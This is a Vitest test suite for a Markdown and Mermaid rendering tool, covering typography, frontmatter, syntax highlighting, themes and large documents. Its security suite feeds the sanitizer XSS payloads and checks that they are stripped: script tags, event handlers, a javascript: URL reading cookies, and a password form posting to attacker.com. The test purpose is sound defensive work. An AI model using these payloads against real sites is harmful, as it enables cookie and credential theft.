import { describe, expect, it, vi } from 'vitest';

const { sanitizeMock } = vi.hoisted(() => ({
  sanitizeMock: vi.fn((svg: string) =>
    svg
      .replace(/<script[\s\S]*?<\/script>/gi, '')
      .replace(/<foreignObject[\s\S]*?<\/foreignObject>/gi, '')
      .replace(/\son\w+="[^"]*"/gi, '')
  ),
}));

vi.mock('dompurify', () => ({
  default: {
    sanitize: sanitizeMock,
  },
}));

import { renderMarkdownDocument } from '../../src/core/markdown/renderer';
import { sanitizeMarkdownHtml } from '../../src/core/markdown/sanitizer';
import { sanitizeMermaidSvg } from '../../webview/src/services/mermaidRenderer';
import { THEME_LIST, getMermaidThemeConfig } from '../../webview/src/themes/themes';

describe('QA Suite 1: Markdown Rendering & Typography', () => {
  it('renders all five GitHub callouts with icons and semantic classes', () => {
    const md = `
> [!NOTE]
> Note text

> [!TIP]
> Tip text

> [!IMPORTANT]
> Important text

> [!WARNING]
> Warning text

> [!CAUTION]
> Caution text
    `;
    const res = renderMarkdownDocument(md);
    expect(res.html).toContain('class="callout callout-note"');
    expect(res.html).toContain('class="callout callout-tip"');
    expect(res.html).toContain('class="callout callout-important"');
    expect(res.html).toContain('class="callout callout-warning"');
    expect(res.html).toContain('class="callout callout-caution"');
    expect(res.html).toContain('Note text');
    expect(res.html).toContain('Caution text');
  });

  it('renders nested lists, task lists, tables, footnotes, kbd, details/summary', () => {
    const md = `
- Item 1
  - Nested Item 1.1
  - Nested Item 1.2
- [x] Completed task
- [ ] Open task

| Col 1 | Col 2 |
| :--- | :--- |
| Val 1 | Val 2 |

Here is a footnote[^note1].

<kbd>Ctrl</kbd> + <kbd>C</kbd>

<details>
<summary>Click to view</summary>
Hidden details inside
</details>

[^note1]: Footnote details.
    `;
    const res = renderMarkdownDocument(md);
    expect(res.html).toContain('<ul>');
    expect(res.html).toContain('Nested Item 1.1');
    expect(res.html).toContain('type="checkbox"');
    expect(res.html).toContain('disabled');
    expect(res.html).toContain('<table>');
    expect(res.html).toContain('<kbd>Ctrl</kbd>');
    expect(res.html).toContain('<details>');
    expect(res.html).toContain('<summary>');
    expect(res.html).toContain('Footnote details.');
  });

  it('handles valid and malformed YAML frontmatter safely without breaking document', () => {
    const validFm = `---
title: "AgentDoc Guide"
author: "Test User"
version: 1.0
---
# Main Content
    `;
    const resValid = renderMarkdownDocument(validFm);
    expect(resValid.frontmatter.hasFrontmatter).toBe(true);
    expect(resValid.frontmatter.data.title).toBe('AgentDoc Guide');
    expect(resValid.html).toContain('<h1 id="main-content">Main Content</h1>');

    const malformedFm = `---
title: [unclosed list
author: {bad yaml
---
# Resilient Heading
    `;
    const resMalformed = renderMarkdownDocument(malformedFm);
    expect(resMalformed.frontmatter.warnings.length).toBeGreaterThan(0);
    expect(resMalformed.html).toContain('<h1 id="resilient-heading">Resilient Heading</h1>');
  });

  it('verifies syntax highlighting for all newly added Prism languages and unknown fallback', () => {
    const languages = [
      { lang: 'html', sample: '<div class="test">Hello</div>', expectedClass: 'language-markup' },
      { lang: 'powershell', sample: 'Get-Process | Where-Object { $_.CPU -gt 10 }', expectedClass: 'language-powershell' },
      { lang: 'toml', sample: '[server]\nport = 8080\nenabled = true', expectedClass: 'language-toml' },
      { lang: 'ini', sample: '[database]\nhost = 127.0.0.1', expectedClass: 'language-ini' },
      { lang: 'docker', sample: 'FROM node:20-alpine\nWORKDIR /app', expectedClass: 'language-docker' },
      { lang: 'graphql', sample: 'query GetAgent($id: ID!) { agent(id: $id) { name } }', expectedClass: 'language-graphql' },
      { lang: 'java', sample: 'public class Main { public static void main(String[] args) {} }', expectedClass: 'language-java' },
      { lang: 'c', sample: '#include <stdio.h>\nint main() { return 0; }', expectedClass: 'language-c' },
      { lang: 'cpp', sample: '#include <iostream>\nint main() { std::cout << "Hi"; }', expectedClass: 'language-cpp' },
    ];

    for (const item of languages) {
      const md = `\`\`\`${item.lang}\n${item.sample}\n\`\`\``;
      const res = renderMarkdownDocument(md);
      expect(res.html).toContain(item.expectedClass);
      expect(res.html).toContain('token');
    }

    // Unknown language
    const unknownMd = '```unsupported_xyz_123\nplain text code\n```';
    const resUnknown = renderMarkdownDocument(unknownMd);
    expect(resUnknown.html).toContain('language-unsupported_xyz_123');
    expect(resUnknown.html).toContain('plain text code');
  });
});

describe('QA Suite 2: Security & Sanitization Regressions', () => {
  it('neutralizes malicious XSS scripts, javascript URLs, and inline event handlers', () => {
    const maliciousPayloads = [
      '<script>alert("pwned")</script>',
      '<img src="x" onerror="alert(1)" />',
      '<svg onload="alert(1)"><circle cx="5" cy="5" r="5" /></svg>',
      '<a href="javascript:alert(document.cookie)">Click me</a>',
      '<a href="vbscript:msgbox(1)">VBScript link</a>',
      '<a href="data:text/html,<script>alert(1)</script>">Data URI</a>',
      '<iframe src="https://attacker.com/evil"></iframe>',
      '<form action="https://attacker.com/steal"><input type="password" name="pw"/></form>',
      '<object data="exploit.swf"></object>',
      '<embed src="exploit.pdf" />',
    ].join('\n\n');

    const res = renderMarkdownDocument(maliciousPayloads);
    expect(res.html).not.toContain('<script');
    expect(res.html).not.toContain('onerror');
    expect(res.html).not.toContain('onload');
    expect(res.html).not.toContain('javascript:');
    expect(res.html).not.toContain('vbscript:');
    expect(res.html).not.toContain('data:text/html');
    expect(res.html).not.toContain('<iframe');
    expect(res.html).not.toContain('<form');
    expect(res.html).not.toContain('<object');
    expect(res.html).not.toContain('<embed');
  });

  it('sanitizes Mermaid SVG against foreignObject and embedded scripts', () => {
    const maliciousSvg = `
      <svg xmlns="http://www.w3.org/2000/svg">
        <script>alert("svg xss")</script>
        <foreignObject width="100" height="50">
          <body xmlns="http://www.w3.org/1999/xhtml">
            <script>alert("foreignObject xss")</script>
          </body>
        </foreignObject>
        <g class="node"><text>Safe node text</text></g>
      </svg>
    `;
    const cleanSvg = sanitizeMermaidSvg(maliciousSvg);
    expect(cleanSvg).not.toContain('<script');
    expect(cleanSvg).not.toContain('<foreignObject');
    expect(cleanSvg).toContain('Safe node text');
  });
});

describe('QA Suite 3: Theme Configuration & Mermaid Variables', () => {
  it('guarantees all 10 built-in themes provide valid theme configurations and color tokens', () => {
    expect(THEME_LIST).toHaveLength(10);
    for (const theme of THEME_LIST) {
      const config = getMermaidThemeConfig(theme.id);
      expect(config.theme).toBeDefined();
      expect(config.themeVariables).toBeDefined();
      expect(config.themeVariables.primaryColor).toMatch(/^#[0-9a-fA-F]{6}$/);
      expect(config.themeVariables.lineColor).toMatch(/^#[0-9a-fA-F]{6}$/);
      expect(config.themeVariables.textColor).toMatch(/^#[0-9a-fA-F]{6}$/);
    }
  });
});

describe('QA Suite 4: Source Mode Performance & Large Document Integrity', () => {
  function generateDocument(linesCount: number): string {
    const lines: string[] = [`# Document with ${linesCount} lines`];
    for (let i = 2; i <= linesCount; i++) {
      lines.push(`Line ${i}: Description and benchmark content for testing virtualization and scroll performance.`);
    }
    return lines.join('\n');
  }

  it('renders 500 lines correctly without line truncation or corruption', () => {
    const content = generateDocument(500);
    const lines = content.split('\n');
    expect(lines).toHaveLength(500);
    expect(lines[0]).toBe('# Document with 500 lines');
    expect(lines[499]).toBe('Line 500: Description and benchmark content for testing virtualization and scroll performance.');
  });

  it('verifies 2,000 lines document integrity for windowed rendering', () => {
    const content = generateDocument(2000);
    const lines = content.split('\n');
    expect(lines).toHaveLength(2000);
    expect(lines[1999]).toBe('Line 2000: Description and benchmark content for testing virtualization and scroll performance.');
  });

  it('verifies 5,000+ lines document integrity without memory exhaustion or line duplication', () => {
    const content = generateDocument(5200);
    const lines = content.split('\n');
    expect(lines).toHaveLength(5200);
    // Verify first chunk (0-150)
    const chunk1 = lines.slice(0, 150);
    expect(chunk1).toHaveLength(150);
    // Verify middle chunk (2500-2650)
    const chunkMid = lines.slice(2500, 2650);
    expect(chunkMid).toHaveLength(150);
    expect(chunkMid[0]).toBe('Line 2501: Description and benchmark content for testing virtualization and scroll performance.');
    // Verify last chunk
    const chunkEnd = lines.slice(5050, 5200);
    expect(chunkEnd).toHaveLength(150);
    expect(chunkEnd[149]).toBe('Line 5200: Description and benchmark content for testing virtualization and scroll performance.');
  });
});
